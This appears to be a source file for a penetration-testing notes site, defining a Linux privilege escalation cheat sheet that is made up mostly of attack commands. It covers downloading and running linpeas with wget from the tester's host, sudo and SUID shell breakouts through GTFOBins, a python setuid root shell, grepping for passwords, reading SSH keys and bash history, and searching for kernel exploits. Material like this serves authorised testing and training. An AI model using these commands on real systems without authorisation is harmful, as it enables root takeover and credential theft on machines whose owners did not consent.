import { h2, h3, h4, p, cmd, code, note } from '../../lib.mjs';

export default {
  slug: 'linux/linux_local_privilege_escalation',
  title: 'Linux Privilege Escalation',
  eyebrow: 'sudo -l',
  lead: 'From a low-priv shell to root. Enumerate automatically, then work the obvious wins: sudo, SUID, cron, capabilities, kernel.',
  body: [
    h2('First look'),
    cmd('id; sudo -l; uname -a; hostname'),
    cmd('cat /etc/os-release; cat /etc/passwd | grep -v nologin'),

    h2('Automated enumeration'),
    cmd('wget http://$local_ip:$local_port/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh'),
    cmd('./linenum.sh', { note: 'alternative' }),
    note('Serve the scripts from your box with `python3 -m http.server $local_port`. Always read the output top-down — linpeas highlights likely wins in red/yellow.'),

    h2('sudo'),
    cmd('sudo -l'),
    p('Any `NOPASSWD` binary → check [GTFOBins](https://gtfobins.github.io/) for a sudo breakout. Example (`find`):'),
    cmd('sudo find . -exec /bin/sh \\; -quit'),
    note('Also check sudo version for CVEs (e.g. Baron Samedit `CVE-2021-3156`).'),

    h2('SUID / SGID binaries'),
    cmd('find / -perm -4000 -type f 2>/dev/null'),
    p('Cross-reference each against GTFOBins for a SUID breakout.'),
    code('# e.g. if /usr/bin/env is SUID:\n/usr/bin/env /bin/sh -p', 'bash'),

    h2('Capabilities'),
    cmd('getcap -r / 2>/dev/null'),
    p('`cap_setuid+ep` on python/perl → instant root:'),
    code('/usr/bin/python3 -c \'import os;os.setuid(0);os.system("/bin/bash")\'', 'bash'),

    h2('Cron jobs'),
    cmd('cat /etc/crontab; ls -la /etc/cron.*'),
    cmd('grep -rnw /etc -e "CRON" 2>/dev/null'),
    p('A root cron running a world-writable script or a wildcard (`tar *`, `rsync`) is exploitable — overwrite the script or inject a wildcard arg.'),

    h2('Writable / credentials'),
    cmd('find / -writable -type d 2>/dev/null | grep -vE "^/proc|^/sys"'),
    cmd('grep -rniE "password|passwd|secret" /var/www /etc 2>/dev/null | head'),
    cmd('ls -la /home/*/.ssh 2>/dev/null; cat ~/.bash_history 2>/dev/null'),

    h2('Kernel exploits (last resort)'),
    cmd('uname -r'),
    cmd('searchsploit linux kernel <version>'),
    note('Kernel exploits can crash the box — prefer misconfig routes first, and confirm the exact kernel/distro before running anything.'),
  ],
};
